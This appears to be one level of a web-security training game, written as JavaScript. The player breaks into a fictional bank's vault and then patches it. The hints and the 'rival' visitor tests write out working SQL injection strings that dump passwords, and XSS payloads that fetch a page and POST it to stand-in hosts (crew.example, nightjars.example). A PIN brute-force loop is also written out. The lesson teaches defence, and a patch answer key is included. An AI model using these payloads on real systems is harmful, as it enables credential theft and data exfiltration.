JOBS.push({
  id: '12', title: 'The Nephew\'s Vault', term: 4, start: '/',
  pitch: 'A new bank, built in a weekend, by someone who has never met you.',
  tools: ['page', 'requests', 'cookies', 'console', 'drop'],
  state: () => ({
    tables: {
      services: table(['name', 'details'], ['Polo', 'Horses included. Please return them.'], ['Butlers', 'By the hour or by the sigh.'], ['Yachts', 'We have a very tall one.'], ['Spoon storage', 'For when one drawer is not enough.']),
      users: table(['id', 'username', 'name', 'role', 'password'], [1, 'tarquin', 'Tarquin Pinch', 'assistant', PASSWORDS.tarquin], [2, 'pinch', 'Desmond Pinch', 'manager', null]),
      messages: table(['id', 'sender', 'text'], [1, 'Tarquin Pinch', 'Uncle! The website is <i>finished</i>. You can put <b>anything</b> in these messages.'], [2, 'Tarquin Pinch', 'Uncle, please read your messages. Just ring if you want me.']),
      vault: table(['id', 'phrase', 'pin', 'wrong_tries', 'contents'], [1, 'HERRING AT DAWN', '741', 0, 'Two papers. One: the true deed to 9 Baths Lane, in the name of Odile Crumb. Two: a ledger titled "Rounding". One penny, from every customer, every night, since 1987.']),
    },
    sessions: signedIn('pinch'),
  }),
  setup: (ctx) => ctx.pinch.setCookie('session', SID.pinch, { httpOnly: true, sameSite: 'lax' }),
  victim: { label: 'Ring for Uncle Desmond', url: '/desk', seen: 'Mr Pinch is reading his messages' },
  dropHelp: 'Anything requested from https://crew.example/ shows up here, along with whatever was added to the address or sent with it.',
  brief: [
    ['crumb', 'Last lesson. No new tools, and no new tricks. You already know everything you need.'],
    ['stitch', 'Pelican Private. Tarquin built the lot in a weekend, and he hasn\'t seen any of the locks you fixed at the main branch.'],
    ['barnaby', 'I\'ve got the engine running! It\'s a tandem, so it\'s more that I\'m sitting on it.'],
    ['crumb', 'The demolition crew comes on Friday. Get into that vault, and mind the horses.'],
  ],
  goal: 'Open the private vault',
  stages: [
    { text: 'Get in through the staff entrance', test: (ex) => ex.who === 'you' && ex.path === '/desk' && ex.status === 200 },
    { text: 'Learn the vault phrase', test: (ex, ctx) => (ex.who === 'you' && ex.res.includes('HERRING AT DAWN')) || dropText(ctx.world.drops).includes('HERRING AT DAWN') },
    { text: 'Open the vault', test: (ex) => ex.who === 'you' && ex.res.includes('The vault is open') },
  ],
  loot: 'the true deed to 9 Baths Lane',
  bonus: { text: 'Leave Pinch a message that says goodbye', test: (ex) => ex.who === 'you' && ex.path === '/messages' && /good\s*bye|farewell/i.test(ex.form.text ?? '') },
  hints: [
    'Three locks, one at a time. You need a staff sign-in, then something only Pinch can see, then a short PIN. You\'ve done all three before.',
    'The staff entrance itself is solid. The concierge\'s search box isn\'t. It shows two columns, so your UNION needs two as well. Start with sqlite_master.',
    'Once you\'re at the desk, messages are shown without escaping, and Pinch reads them. His cookie is HttpOnly, so you can\'t steal it. Have his browser fetch /office and send the text to the drop box.',
    '1. Search:  \' UNION SELECT username, password FROM users --\n\n2. Sign in as tarquin and send this message, then ring for Uncle Desmond:\n<script>fetch(\'/office\').then(r => r.text()).then(t => fetch(\'https://crew.example/\', { method: \'POST\', body: t }))</script>\n\n3. In the Console:\nfor (let n = 0; n < 1000; n++) {\n  const pin = String(n).padStart(3, \'0\');\n  const r = await fetch(\'/vault\', { method: \'POST\', body: new URLSearchParams({ phrase: \'herring at dawn\', pin }) });\n  if (r.ok) { console.log(pin, await r.text()); break; }\n}',
  ],
  how: [
    'You used three ordinary mistakes in a row: injection gave you a password, a script gave you the phrase, and patience gave you the PIN.',
    'Real break-ins look like this. Each hole alone might have been called minor. It\'s the route between them that opens the vault.',
  ],
  patchBrief: [
    ['crumb', 'One penny. From every customer, every night, since 1987. That is not rounding. That is a career.'],
    ['stitch', 'One last bit of tidying before we take this to the police. There are three holes in one file, and nobody\'s going to point at them for you.'],
    ['barnaby', 'And hurry up, my legs have gone to sleep.'],
  ],
  patchTask: 'Close all three routes. The staff and their terrible customers must still be served.',
  patchHints: [
    'The three you used: the concierge\'s search, the messages on the staff desk, and the vault PIN.',
    'A placeholder for the search, esc() around the message text, and a count of wrong tries for the PIN. The vault table has a wrong_tries column.',
    'Search:\ndb.query(\'SELECT name, details FROM services WHERE name LIKE ?\', [`%${q}%`])\n\nMessages:\n${esc(m.text)}\n\nVault, before the PIN check:\nif (vault.wrong_tries >= 5) return res.status(429).html(show(\'Frozen\', \'\', user));\n\nInside the wrong-PIN branch:\ndb.run(\'UPDATE vault SET wrong_tries = wrong_tries + 1 WHERE id = 1\');\n\nAnd set it back to 0 when the vault opens.',
  ],
  visitors: [
    { who: 'duchess', says: 'One requires a yacht. A tall one.', async run(v) {
      const r = await v.browser('duchess').request('/services?q=yacht');
      need(fine(r) && r.res.includes('very tall one') && !r.res.includes('Polo'), 'One asked for a yacht, and the concierge drew a blank.');
    } },
    { who: 'duchess', says: 'Do you have a butler\'s butler?', async run(v) {
      const r = await v.browser('duchess').request('/services?q=' + encodeURIComponent("butler's"));
      need(!crashed(r), 'One typed an apostrophe, and the establishment collapsed.');
    } },
    { who: 'tarquin', says: 'Uncle, 3 < 4 & that\'s maths!', async run(v) {
      const b = v.browser('tarquin');
      await b.post('/signin', { username: 'tarquin', password: PASSWORDS.tarquin });
      const r = await b.post('/messages', { text: 'Uncle, 3 < 4 & that\'s maths!' });
      need(fine(r) && textOf(r).includes('Uncle, 3 < 4 & that\'s maths!'), 'I sent Uncle a message and it came out wrong. It had maths in it!');
    } },
    { who: 'pinch', says: 'Open. OPEN. Oh, 741.', async run(v) {
      const b = await v.pinch();
      for (let i = 0; i < 3; i++) {
        await b.post('/vault', { phrase: 'herring at dawn', pin: '147' });
        await b.post('/vault', { phrase: 'herring at dawn', pin: '714' });
        const r = await b.post('/vault', { phrase: 'herring at dawn', pin: '741' });
        need(fine(r) && r.res.includes('true deed'), 'I fumbled the PIN twice and then got it right. Still locked! It\'s MY stolen property!');
      }
    } },
    { who: 'magpie', rival: true, says: 'What services do you have... in the users table?', async run(v) {
      for (const q of ["' UNION SELECT username, password FROM users --", "%' union/**/select username, password from users --", "'' UNION SELECT username, password FROM users --"]) {
        const r = await v.browser('magpie').request('/services?q=' + encodeURIComponent(q));
        need(!r.res.includes(PASSWORDS.tarquin), `Read the staff passwords by asking the concierge for: ${q}`);
      }
    } },
    { who: 'jackdaw', rival: true, says: 'A message for your uncle.', async run(v) {
      const b = v.browser('tarquin');
      await b.post('/signin', { username: 'tarquin', password: PASSWORDS.tarquin });
      await scriptAttack(v, [['', '<script>fetch("https://nightjars.example/a")</script>'], ['', '<img src=x onerror="fetch(\'/office\').then(r => r.text()).then(t => fetch(\'https://nightjars.example/\', { method: \'POST\', body: t }))">'], ['', '<svg onload="fetch(\'https://nightjars.example/c\')"></svg>']],
        'Sent a message with a script in it, and Pinch\'s browser read me his office wall.', { browser: b, to: '/messages', pinch: await v.pinch(), read: BANK + '/desk' });
    } },
    { who: 'shrike', rival: true, says: 'Seven hundred and forty? Seven hundred and forty-one?', async run(v) {
      for (let i = 0; i < 31; i++) {
        const b = v.browser('tarquin', { ip: `203.0.113.${i}` });
        await b.post('/signin', { username: 'tarquin', password: PASSWORDS.tarquin });
        const r = await b.post('/vault', { phrase: 'herring at dawn', pin: String(711 + i) });
        need(!r.res.includes('true deed'), 'Guessed 30 wrong PINs, signing in afresh each time. Nobody stopped me before I hit the right one.');
      }
    } },
  ],
  card: {
    name: 'Chained attacks', formal: 'Attack chains',
    what: 'Several small holes, each forgivable alone, joined into a route from the front page to the vault.',
    spot: 'Ask of every small bug: what would someone be able to do next?',
    fix: ['Fix the small ones. They are steps.', 'Add layers, so that one mistake isn\'t the whole story.', 'Assume someone will get in, and limit what they can reach from there.'],
    real: 'Most published breach reports read as a chain: one leaked password, one over-trusting page, one door that was never meant to be reachable.',
  },
});
